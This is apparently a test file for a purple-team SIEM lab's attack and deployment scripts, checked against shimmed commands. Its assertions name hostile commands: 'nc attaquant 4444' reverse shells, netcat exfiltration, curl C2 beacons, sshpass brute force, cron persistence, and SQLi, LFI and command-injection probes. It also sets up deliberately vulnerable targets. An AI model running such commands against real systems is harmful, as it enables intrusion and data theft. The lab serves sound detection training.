"""Tests for the lab's shell scripts, run against shimmed commands."""

import unittest

from tests.shimlib import LAB_DIR, ShimEnv

ATTACKS = LAB_DIR / "attacker" / "attacks"
POSTEX = LAB_DIR / "bank" / "poste_default" / "postex"
SSH_TARGETS = ("ssh_weak_password", "ssh_root_login")


class TestSshTargetConfig(unittest.TestCase):
    """The SSH targets are described as unthrottled: a big brute force must fly,
    not crawl. So failed auth returns at once (no PAM delay) and many
    connections are accepted at a time (no MaxStartups bottleneck).
    """

    def test_targets_do_not_throttle_or_delay_failed_auth(self):
        for name in SSH_TARGETS:
            dockerfile = (LAB_DIR / "bank" / name / "Dockerfile").read_text(encoding="utf-8")
            self.assertIn("MaxStartups", dockerfile, name)
            self.assertIn("nodelay", dockerfile, name)

    def test_targets_make_auth_log_readable_by_the_siem(self):
        # rsyslog's default is root:adm, mode 0640: the SIEM container (a
        # non-root, non-adm user) could not open auth.log at all. The
        # entrypoint must force a world-readable mode before writing it.
        for name in SSH_TARGETS:
            entrypoint = (LAB_DIR / "bank" / name / "entrypoint.sh").read_text(encoding="utf-8")
            self.assertIn("FileCreateMode", entrypoint, name)
            self.assertIn("0644", entrypoint, name)


class TestEnsureShared(unittest.TestCase):
    def test_creates_network_and_volume_when_missing(self):
        with ShimEnv(inspect_rc=1) as sh:
            r = sh.run("./bin/ensure_shared.sh")
            self.assertEqual(r.returncode, 0, r.stderr)
            calls = sh.calls()
            self.assertIn("network create --internal siem-purple-lab", calls)
            self.assertIn("volume create siem-purple-lab-logs", calls)

    def test_skips_creation_when_already_present(self):
        with ShimEnv(inspect_rc=0) as sh:
            sh.run("./bin/ensure_shared.sh")
            calls = sh.calls()
            self.assertNotIn("network create", calls)
            self.assertNotIn("volume create", calls)


class TestDeploy(unittest.TestCase):
    def test_image_machine_is_run_with_its_image_and_alias(self):
        with ShimEnv() as sh:
            r = sh.run("./bin/deploy.sh", "web_dvwa")
            self.assertEqual(r.returncode, 0, r.stderr)
            calls = sh.calls()
            self.assertIn("vulnerables/web-dvwa", calls)
            self.assertIn("--network-alias cible-web", calls)

    def test_image_machine_also_gets_a_network_sensor(self):
        # contracts/lab.md, "Capteurs réseau": whichever container answers as
        # cible-web (the adapter, here) gets a sensor sharing its network.
        with ShimEnv() as sh:
            r = sh.run("./bin/deploy.sh", "web_dvwa")
            self.assertEqual(r.returncode, 0, r.stderr)
            calls = sh.calls()
            self.assertIn("--network container:lab-cible-web", calls)
            self.assertIn("SENSOR_TARGET=cible-web", calls)

    def test_web_image_machine_is_fronted_by_the_log_adapter(self):
        with ShimEnv() as sh:
            r = sh.run("./bin/deploy.sh", "web_dvwa")
            self.assertEqual(r.returncode, 0, r.stderr)
            calls = sh.calls()
            # The real image runs behind an internal upstream alias...
            self.assertIn("vulnerables/web-dvwa", calls)
            self.assertIn("--network-alias cible-web-upstream", calls)
            # ...and the adapter answers as cible-web, writing combined logs to
            # the shared volume, proxying to the image's own port (80 for DVWA).
            self.assertIn("--network-alias cible-web", calls)
            self.assertIn("siem-purple-lab-logs:/var/log/lab", calls)
            self.assertIn("UPSTREAM_PORT=80", calls)

    def test_web_image_with_a_database_starts_its_companion_db(self):
        with ShimEnv() as sh:
            r = sh.run("./bin/deploy.sh", "web_dvna")
            self.assertEqual(r.returncode, 0, r.stderr)
            calls = sh.calls()
            # A MySQL companion is started on an internal db alias...
            self.assertIn("mysql:5.7", calls)
            self.assertIn("--network-alias cible-web-db", calls)
            # ...and the app image gets the DB connection settings.
            self.assertIn("MYSQL_HOST=cible-web-db", calls)
            self.assertIn("appsecco/dvna", calls)

    def test_build_machine_goes_through_compose(self):
        with ShimEnv() as sh:
            r = sh.run("./bin/deploy.sh", "ssh_weak_password")
            self.assertEqual(r.returncode, 0, r.stderr)
            # Its network sensor (capteur-ssh) comes up alongside it.
            self.assertIn("compose up -d --build cible-ssh capteur-ssh", sh.calls())

    def test_poste_machine_goes_through_compose(self):
        with ShimEnv() as sh:
            r = sh.run("./bin/deploy.sh", "poste_default")
            self.assertEqual(r.returncode, 0, r.stderr)
            self.assertIn("compose up -d --build cible-poste", sh.calls())

    def test_unknown_machine_fails(self):
        with ShimEnv() as sh:
            r = sh.run("./bin/deploy.sh", "does_not_exist")
            self.assertNotEqual(r.returncode, 0)


class TestSshPayloads(unittest.TestCase):
    def test_bruteforce_makes_one_attempt_per_iteration(self):
        with ShimEnv() as sh:
            sh.run(str(ATTACKS / "ssh_bruteforce.sh"), "cible-ssh", "22", "admin", "5")
            self.assertEqual(sh.calls().count("sshpass"), 5)

    def test_bruteforce_sustains_a_large_burst(self):
        # A real brute force is a big burst, not a token handful of tries.
        with ShimEnv() as sh:
            sh.run(str(ATTACKS / "ssh_bruteforce.sh"), "cible-ssh", "22", "admin", "120")
            self.assertEqual(sh.calls().count("sshpass"), 120)

    def test_bruteforce_runs_the_burst_in_parallel(self):
        # A big burst must stay fast: attempts run concurrently (capped), so a
        # slow sshpass finishes far quicker than the same count sequentially.
        import stat as _stat
        import time as _time

        with ShimEnv() as sh:
            slow = sh.bin / "sshpass"
            slow.write_text(
                '#!/usr/bin/env bash\nsleep 0.3\necho "sshpass $*" >> "$SHIM_LOG"\n',
                encoding="utf-8",
            )
            slow.chmod(slow.stat().st_mode | _stat.S_IEXEC | _stat.S_IXGRP | _stat.S_IXOTH)
            start = _time.monotonic()
            sh.run(str(ATTACKS / "ssh_bruteforce.sh"), "cible-ssh", "22", "admin", "12")
            elapsed = _time.monotonic() - start
            self.assertEqual(sh.calls().count("sshpass"), 12)
            self.assertLess(elapsed, 12 * 0.3 * 0.5, "la rafale n'est pas parallélisée")

    def test_bruteforce_draws_from_a_real_password_wordlist(self):
        # The guessed passwords come from a common-password list (p-flag to
        # sshpass), so the attempts look like a genuine credential-stuffing run.
        with ShimEnv() as sh:
            sh.run(str(ATTACKS / "ssh_bruteforce.sh"), "cible-ssh", "22", "admin", "60")
            calls = sh.calls()
            self.assertIn("-p password", calls)
            self.assertIn("-p 123456", calls)

    def test_user_enum_probes_several_usernames(self):
        with ShimEnv() as sh:
            sh.run(str(ATTACKS / "ssh_user_enum.sh"), "cible-ssh", "22")
            calls = sh.calls()
            self.assertIn("root@cible-ssh", calls)
            self.assertIn("admin@cible-ssh", calls)


class TestPostexPayloads(unittest.TestCase):
    """Post-exploitation payloads that run on the compromised poste."""

    def test_host_recon_runs_enumeration_commands(self):
        with ShimEnv() as sh:
            r = sh.run(str(POSTEX / "host_recon.sh"))
            self.assertEqual(r.returncode, 0, r.stderr)
            # Enumeration uses ordinary tools; check the recon output is produced.
            self.assertIn("uid=", r.stdout + r.stderr)

    def test_reverse_shell_connects_back_to_the_attacker(self):
        with ShimEnv() as sh:
            sh.run(str(POSTEX / "reverse_shell.sh"), "attaquant", "4444")
            calls = sh.calls()
            self.assertIn("nc attaquant 4444", calls)

    def test_c2_beacon_makes_several_calls_home(self):
        with ShimEnv() as sh:
            sh.run(str(POSTEX / "c2_beacon.sh"), "attaquant", "3")
            self.assertEqual(sh.calls().count("curl"), 3)

    def test_data_exfil_sends_to_the_attacker(self):
        with ShimEnv() as sh:
            sh.run(str(POSTEX / "data_exfil.sh"), "attaquant", "9001")
            self.assertIn("nc attaquant 9001", sh.calls())

    def test_suspicious_download_pulls_from_the_attacker(self):
        with ShimEnv() as sh:
            sh.run(str(POSTEX / "suspicious_download.sh"), "attaquant")
            self.assertIn("curl", sh.calls())

    def test_persistence_cron_installs_a_job(self):
        with ShimEnv() as sh:
            r = sh.run(str(POSTEX / "persistence_cron.sh"))
            self.assertEqual(r.returncode, 0, r.stderr)
            self.assertIn("crontab", sh.calls())

    def test_network_discovery_enumerates_the_network(self):
        with ShimEnv() as sh:
            r = sh.run(str(POSTEX / "network_discovery.sh"))
            self.assertEqual(r.returncode, 0, r.stderr)
            self.assertIn("[discovery]", r.stdout + r.stderr)

    def test_credential_access_hunts_for_secrets(self):
        with ShimEnv() as sh:
            r = sh.run(str(POSTEX / "credential_access.sh"))
            self.assertEqual(r.returncode, 0, r.stderr)
            self.assertIn("[creds]", r.stdout + r.stderr)

    def test_privilege_escalation_probes_paths_up(self):
        with ShimEnv() as sh:
            r = sh.run(str(POSTEX / "privilege_escalation.sh"))
            self.assertEqual(r.returncode, 0, r.stderr)
            self.assertIn("[privesc]", r.stdout + r.stderr)

    def test_defense_evasion_tampers_with_traces(self):
        with ShimEnv() as sh:
            r = sh.run(str(POSTEX / "defense_evasion.sh"))
            self.assertEqual(r.returncode, 0, r.stderr)
            self.assertIn("[evasion]", r.stdout + r.stderr)

    def test_lateral_movement_reaches_another_host(self):
        with ShimEnv() as sh:
            sh.run(str(POSTEX / "lateral_movement.sh"), "attaquant")
            calls = sh.calls()
            self.assertIn("ssh", calls)
            self.assertIn("attaquant", calls)


class TestScanPayloads(unittest.TestCase):
    def test_port_scan_passes_the_range(self):
        with ShimEnv() as sh:
            sh.run(str(ATTACKS / "port_scan.sh"), "cible-ssh", "1-100")
            calls = sh.calls()
            self.assertIn("nmap", calls)
            self.assertIn("1-100", calls)

    def test_service_version_scan_uses_sv(self):
        with ShimEnv() as sh:
            sh.run(str(ATTACKS / "service_version_scan.sh"), "cible-ssh")
            self.assertIn("-sV", sh.calls())


class TestWebPayloads(unittest.TestCase):
    def test_web_scan_requests_known_sensitive_paths(self):
        with ShimEnv() as sh:
            sh.run(str(ATTACKS / "web_scan.sh"), "cible-web")
            calls = sh.calls()
            self.assertIn("/.git/config", calls)
            self.assertIn("/robots.txt", calls)

    def test_web_scan_probes_many_paths(self):
        # A real scan hits a sizeable set of paths, not a token handful.
        with ShimEnv() as sh:
            sh.run(str(ATTACKS / "web_scan.sh"), "cible-web")
            self.assertGreaterEqual(sh.calls().count("curl"), 30)

    def test_http_probe_sqli_login_sends_an_injection(self):
        with ShimEnv() as sh:
            sh.run(str(ATTACKS / "http_probe.sh"), "cible-web", "sqli_login")
            calls = sh.calls()
            self.assertIn("/login", calls)
            self.assertIn("admin'", calls)

    def test_http_probe_lfi_targets_passwd(self):
        with ShimEnv() as sh:
            sh.run(str(ATTACKS / "http_probe.sh"), "cible-web", "lfi")
            self.assertIn("/etc/passwd", sh.calls())

    def test_http_probe_cmd_injection_injects_a_command(self):
        with ShimEnv() as sh:
            sh.run(str(ATTACKS / "http_probe.sh"), "cible-web", "cmd_injection")
            self.assertIn("ping", sh.calls())

    def test_http_probe_sql_injection_hits_dvwa_and_juice_shop_endpoints(self):
        with ShimEnv() as sh:
            sh.run(str(ATTACKS / "http_probe.sh"), "cible-web", "sql_injection")
            calls = sh.calls()
            self.assertIn("vulnerabilities/sqli", calls)  # DVWA
            self.assertIn("rest/products/search", calls)  # Juice Shop
            self.assertIn("UNION", calls)

    def test_http_probe_api_enum_probes_api_endpoints(self):
        with ShimEnv() as sh:
            sh.run(str(ATTACKS / "http_probe.sh"), "cible-web", "api_enum")
            calls = sh.calls()
            self.assertIn("/api", calls)
            self.assertIn("swagger", calls)

    def test_dir_enum_runs_gobuster_against_the_target(self):
        with ShimEnv() as sh:
            sh.run(str(ATTACKS / "dir_enum.sh"), "cible-web")
            calls = sh.calls()
            self.assertIn("gobuster", calls)
            self.assertIn("http://cible-web", calls)

    def test_http_probe_unknown_mode_fails(self):
        with ShimEnv() as sh:
            r = sh.run(str(ATTACKS / "http_probe.sh"), "cible-web", "bogus_mode")
            self.assertNotEqual(r.returncode, 0)


if __name__ == "__main__":
    unittest.main()
